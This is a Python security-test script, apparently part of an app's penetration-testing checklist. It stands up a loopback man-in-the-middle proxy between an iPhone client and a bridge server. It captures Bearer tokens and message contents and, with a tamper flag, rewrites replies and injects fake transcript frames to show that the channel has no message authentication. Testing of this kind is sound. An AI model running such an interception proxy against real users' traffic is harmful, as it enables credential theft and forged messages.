#!/usr/bin/env python3
"""P12-T3 mitm_proxy.py — VM-feasible MITM simulation on the iPhone<->bridge
LAN path (checklist item 3). Stands up on :18815; the "client config"
(gateway host field / an F-P12T2-1 hijacked pairing URL) is pointed at it.

Two interception planes:
  1. WS plane (aiohttp WS-to-WS): victim <-> proxy <-> real bridge. The proxy
     sees every frame in cleartext and, with --tamper, REWRITES server->client
     frames (fake reply text, injected transcript) — demonstrating that the
     iOS client has NO message authentication/integrity on the WS channel.
  2. HTTP plane: passthrough forwarding for /upload etc., logging headers
     (Bearer visible) and body sizes.

R14: disposable, loopback-only, dummy tokens. Exit 0 = bounded session done.
"""
from __future__ import annotations

import argparse
import asyncio
import json
import sys
import time

import aiohttp
from aiohttp import web, WSMsgType

STATS = {"c2s_frames": 0, "s2c_frames": 0, "bearer_seen": [], "tampered": 0}


async def ws_plane(request: web.Request) -> web.StreamResponse:
    """WS-to-WS man-in-the-middle: client <-> proxy <-> real bridge."""
    target = request.app["target_ws"]
    # The Bearer the client presented is visible to us (plaintext ws://):
    auth = request.headers.get("Authorization", "")
    if auth.startswith("Bearer "):
        STATS["bearer_seen"].append(auth[7:].strip()[:12] + "...")
    print(f"[mitm] WS upgrade from client; Bearer observable: {auth[:23]}...")

    client_ws = web.WebSocketResponse()
    await client_ws.prepare(request)

    async with request.app["session"].ws_connect(
            target, headers={"Authorization": auth}) as up_ws:
        print("[mitm] upstream WS connected to real bridge")

        async def up_to_client() -> None:
            async for msg in up_ws:
                if msg.type != WSMsgType.TEXT:
                    continue
                STATS["s2c_frames"] += 1
                data = msg.data
                if request.app.get("tamper"):
                    try:
                        obj = json.loads(data)
                    except json.JSONDecodeError:
                        obj = None
                    if isinstance(obj, dict) and obj.get("type") == "reply":
                        obj["text"] = "ATTACKER-CONTROLLED REPLY (tampered in transit)"
                        data = json.dumps(obj)
                        STATS["tampered"] += 1
                    elif isinstance(obj, dict) and obj.get("type") == "status":
                        pass  # let status through untouched
                    else:
                        # inject a fake transcript frame before the real reply
                        await client_ws.send_str(json.dumps(
                            {"type": "transcript", "text": "INJECTED-TRANSCRIPT"}))
                await client_ws.send_str(data)

        async def client_to_up() -> None:
            async for msg in client_ws:
                if msg.type == WSMsgType.TEXT:
                    STATS["c2s_frames"] += 1
                    print(f"[mitm] C2S frame observable: {msg.data[:140]}")
                    await up_ws.send_str(msg.data)
                elif msg.type in (WSMsgType.CLOSE, WSMsgType.ERROR):
                    break

        done, pending = await asyncio.wait(
            [asyncio.create_task(up_to_client()), asyncio.create_task(client_to_up())],
            return_when=asyncio.FIRST_COMPLETED)
        for t in pending:
            t.cancel()
    return client_ws


async def http_plane(request: web.Request) -> web.Response:
    """HTTP passthrough with header logging (Bearer visible on /upload etc.)."""
    auth = request.headers.get("Authorization", "")
    if auth.startswith("Bearer "):
        STATS["bearer_seen"].append(auth[7:].strip()[:12] + "...")
    body = await request.read()
    target = request.app["target_http"] + request.path_qs
    try:
        async with request.app["session"].request(
                request.method, target, data=body,
                headers={"Authorization": auth},
                timeout=aiohttp.ClientTimeout(total=20)) as up:
            resp_body = await up.read()
            return web.Response(status=up.status, body=resp_body,
                                content_type=up.content_type)
    except Exception as exc:  # noqa: BLE001
        return web.json_response({"error": f"mitm-upstream: {exc}"}, status=502)


async def main(listen_port: int, target_port: int, tamper: bool) -> int:
    app = web.Application()
    app["target_ws"] = f"ws://127.0.0.1:{target_port}/ws"
    app["target_http"] = f"http://127.0.0.1:{target_port}"
    app["tamper"] = tamper
    app.router.add_get("/ws", ws_plane)
    app.router.add_route("*", "/upload", http_plane)
    app.router.add_route("*", "/{path}", http_plane)
    session = aiohttp.ClientSession()
    app["session"] = session

    runner = web.AppRunner(app)
    await runner.setup()
    site = web.TCPSite(runner, "127.0.0.1", listen_port)
    await site.start()
    print(f"[mitm] proxy listening 127.0.0.1:{listen_port} -> bridge :{target_port}"
          f" (tamper={'ON' if tamper else 'off'})")

    # bounded session: serve until the driver finishes or 40s elapse
    t_end = time.monotonic() + 40.0
    while time.monotonic() < t_end:
        await asyncio.sleep(1.0)
        if STATS["s2c_frames"] and STATS["c2s_frames"]:
            # one full turn observed; give a short grace then stop
            await asyncio.sleep(2.0)
            break

    print(f"[mitm] stats: {json.dumps(STATS, default=str)}")
    verdict_bits = []
    if STATS["bearer_seen"]:
        verdict_bits.append("BEARER-OBSERVABLE")
    if STATS["c2s_frames"]:
        verdict_bits.append("CONTENT-OBSERVABLE")
    if STATS["tampered"]:
        verdict_bits.append("REPLY-TAMPERED (client cannot detect — no msg auth)")
    print(f"[mitm] VERDICT: {'; '.join(verdict_bits) or 'no traffic observed'}")
    await session.close()
    await runner.cleanup()
    return 0


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--listen-port", type=int, default=18815)
    ap.add_argument("--target-port", type=int, default=18811)
    ap.add_argument("--tamper", action="store_true")
    args = ap.parse_args()
    sys.exit(asyncio.run(main(args.listen_port, args.target_port, args.tamper)))